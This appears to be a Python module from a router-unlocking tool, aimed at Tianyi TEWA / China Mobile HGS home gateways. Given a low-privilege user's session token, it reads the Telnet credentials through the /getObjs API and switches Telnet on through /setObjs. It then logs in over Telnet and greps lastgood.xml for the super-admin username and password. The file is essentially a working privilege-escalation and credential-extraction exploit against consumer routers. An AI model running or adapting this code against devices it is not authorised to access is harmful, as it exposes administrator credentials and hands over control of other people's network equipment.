# -*- coding: utf-8 -*-
"""天邑 TEWA / 中国移动 HGS 平台（`/getObjs`、`/setObjs`）。

来源：
  * issue #51 —— TEWA-7100A（移动，COGI.V1.0.0）实测：
      普通 user 账号登录后 `POST /getObjs` 读 `X_CMCC_ServiceManage`（含 Telnet
      用户名/口令），`POST /setObjs` 写 `TelnetEnable=1`，Telnet 上
      `grep 'aucTeleAccount(Name|Password)' /config/work/lastgood.xml` 取超管口令。
  * 52pojie「TEWA-7560B 开启 telnet」帖 —— 同接口的字段名与请求格式：
      `GET /getLogStatus?waitTimeoutMs=500`、`GET/POST /getObjs`、
      `POST /setObjs`（body 是 JSON 数组，Content-Type 却是 form-urlencoded）。

已知接口：

    GET  /getLogStatus?waitTimeoutMs=500
         → {"login": true, "isAdmin": false, "busyLevel": 0}
    POST /getObjs   body: [{"fullPath": "InternetGatewayDevice.DeviceInfo.X_CMCC_ServiceManage."}]
         → [{"TelnetEnable": "0", "TelnetUserName": "CMCCAdmin",
             "TelnetPassword": "...", "fullPath": "..."}]
    POST /setObjs   body: [{"fullPath": "...", "TelnetEnable": "1",
                            "TelnetWANEnable": "0",
                            "TelnetUserName": "...", "TelnetPassword": "..."}]

⚠ 登录接口没有出现在公开资料里。本模块**不自动登录**：需要先在浏览器用贴纸
  账号登录，再把 Cookie 里的 `token` 传给 `--token`（或环境变量 TEWA_TOKEN）。
"""

import http.cookiejar
import json
import re
import time

from .core import Http, Telnet, log

SERVICE_PATH = "InternetGatewayDevice.DeviceInfo.X_CMCC_ServiceManage."
LASTGOOD = "/config/work/lastgood.xml"
STATUS_PATHS = (
    "/getLogStatus?waitTimeoutMs=500",
    "/getLogStatus",
)


def _parse_json(text):
    """设备返回的 JSON 可能带 BOM/前后空白；解析失败返回 {}。"""
    text = (text or "").strip().lstrip("\ufeff")
    if not text:
        return {}
    try:
        return json.loads(text)
    except ValueError:
        pass
    for opener, closer in ("[", "]"), ("{", "}"):
        a, b = text.find(opener), text.rfind(closer)
        if a >= 0 and b > a:
            try:
                return json.loads(text[a:b + 1])
            except ValueError:
                continue
    return {}


def parse_lastgood(text):
    """从 lastgood.xml 文本里取 aucTeleAccountName / aucTeleAccountPassword。

    `<Value Name="aucTeleAccountName" Value="CMCCAdmin"/>`（属性顺序可能不同）
    返回 (user, password, 全部 <Value> 字段)。
    """
    fields = {}
    for tag in re.findall(r"<Value\b[^>]*>", text or ""):
        m = re.search(r'Name="([^"]+)"', tag)
        v = re.search(r'Value="([^"]*)"', tag)
        if m and v:
            fields[m.group(1)] = v.group(1)
    return (fields.get("aucTeleAccountName"), fields.get("aucTeleAccountPassword"), fields)


class Tewa:
    def __init__(self, host, port=80, timeout=8):
        base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
        self.host, self.port = host, port
        self.http = Http(base, timeout)
        self.http.op.addheaders.append(("X-Requested-With", "XMLHttpRequest"))
        self.token = ""

    def set_token(self, token):
        """把浏览器 Cookie 里的 token 写进会话。"""
        self.token = (token or "").strip()
        self.http.cj.set_cookie(http.cookiejar.Cookie(
            version=0, name="token", value=self.token, port=None, port_specified=False,
            domain=self.host, domain_specified=False, domain_initial_dot=False,
            path="/", path_specified=True, secure=False, expires=None,
            discard=True, comment=None, comment_url=None, rest={}, rfc2109=False,
        ))

    # ── 接口 ──
    def logstatus(self):
        for path in STATUS_PATHS:
            try:
                body, st = self.http.get(path)
            except Exception as e:
                log("DEBUG", "GET %s 失败：%s" % (path, e))
                continue
            data = _parse_json(body)
            if isinstance(data, dict) and data:
                return data
        return {}

    def login_ok(self):
        data = self.logstatus()
        return bool(data.get("login"))

    def get_service(self):
        payload = json.dumps([{"fullPath": SERVICE_PATH}], ensure_ascii=False)
        try:
            body, st = self.http.post(
                "/getObjs", payload,
                ctype="application/x-www-form-urlencoded; charset=UTF-8")
        except Exception as e:
            log("WARN", "getObjs 失败：%s" % e)
            return {}
        data = _parse_json(body)
        if isinstance(data, list):
            for item in data:
                if isinstance(item, dict) and item.get("fullPath") == SERVICE_PATH:
                    return item
            return data[0] if data and isinstance(data[0], dict) else {}
        return data if isinstance(data, dict) else {}

    def set_service(self, fields):
        """写 X_CMCC_ServiceManage 对象；返回是否成功。"""
        item = {"fullPath": SERVICE_PATH}
        item.update(fields)
        payload = json.dumps([item], ensure_ascii=False)
        try:
            body, st = self.http.post(
                "/setObjs", payload,
                ctype="application/x-www-form-urlencoded; charset=UTF-8")
        except Exception as e:
            log("WARN", "setObjs 失败：%s" % e)
            return False
        low = (body or "").lower()
        if st == 200 and ("error" not in low and "fail" not in low):
            return True
        log("WARN", "setObjs → %s %s" % (st, (body or "")[:120]))
        return False


def _has_status(data):
    return isinstance(data, dict) and "login" in data and (
        "isAdmin" in data or "busyLevel" in data)


def probe_status(host, port=80, timeout=5):
    """轻量探测：GET /getLogStatus 返回 login/isAdmin 即 TEWA HGS 平台。"""
    try:
        t = Tewa(host, port, timeout)
        return _has_status(t.logstatus())
    except Exception:
        return False


def extract(host, token, port=80, enable_telnet=True, restore=True,
            telnet_port=23, timeout=8, wait=2.0):
    """查询/开启 Telnet → 读取超管口令 →（默认）恢复 TelnetEnable=0。

    返回 dict：{ok, reason, telnet_user, telnet_pwd, admin_user, admin_pwd, ...}
    """
    t = Tewa(host, port, timeout)
    t.set_token(token)

    st = t.logstatus()
    if not st.get("login"):
        log("WARN", "token 无效或已过期（/getLogStatus login=false）")
        return {"ok": False, "reason": "not_logged_in"}

    svc = t.get_service()
    if not svc:
        log("WARN", "getObjs 未返回 X_CMCC_ServiceManage（接口不存在或权限不足）")
        return {"ok": False, "reason": "no_service_object"}

    t_user = str(svc.get("TelnetUserName") or "CMCCAdmin")
    t_pwd = str(svc.get("TelnetPassword") or "")
    enabled = str(svc.get("TelnetEnable") or "") == "1"
    log("DATA", "TelnetEnable=%s，Telnet 账号=%s" % ("1" if enabled else "0", t_user))

    changed = False
    if not enabled:
        if not enable_telnet:
            log("WARN", "Telnet 当前关闭；需要开启请加 --enable-telnet（会写入设备，结束后自动恢复）")
            return {"ok": False, "reason": "telnet_disabled",
                    "telnet_user": t_user, "telnet_pwd": t_pwd}
        fields = {
            "TelnetEnable": "1",
            "TelnetWANEnable": "0",
            "TelnetUserName": t_user,
            "TelnetPassword": t_pwd,
        }
        if not t.set_service(fields):
            return {"ok": False, "reason": "set_telnet_failed",
                    "telnet_user": t_user, "telnet_pwd": t_pwd}
        changed = True
        log("INFO", "已写入 TelnetEnable=1，等待 Telnet 起来…")
        time.sleep(wait)

    result = {"ok": False, "telnet_user": t_user, "telnet_pwd": t_pwd}
    tn = None
    try:
        tn = Telnet(host, telnet_port, timeout=timeout)
        if not tn.login(t_user, [t_pwd]):
            result["reason"] = "telnet_login_failed"
            log("WARN", "Telnet 登录失败（%s）" % t_user)
        else:
            cmd = "grep -E 'aucTeleAccount(Name|Password)' " + LASTGOOD
            out = tn.run(cmd)
            a_user, a_pwd, all_fields = parse_lastgood(out)
            if a_pwd:
                result.update({"ok": True, "admin_user": a_user or "CMCCAdmin",
                               "admin_pwd": a_pwd})
                log("DATA", "超管账号 %s / %s" % (a_user or "CMCCAdmin", a_pwd))
            else:
                result["reason"] = "lastgood_not_parsed"
                log("WARN", "未从 lastgood.xml 解析出 aucTeleAccountPassword")
    except Exception as e:
        result["reason"] = "telnet_error: %s" % e
        log("WARN", "Telnet 读取 lastgood 失败：%s" % e)
    finally:
        if tn:
            try:
                tn.close()
            except Exception:
                pass

    if changed and restore:
        if t.set_service({"TelnetEnable": "0", "TelnetWANEnable": "0",
                          "TelnetUserName": t_user, "TelnetPassword": t_pwd}):
            log("INFO", "已恢复 TelnetEnable=0")
        else:
            log("WARN", "恢复 TelnetEnable=0 失败，请手动确认")
    return result
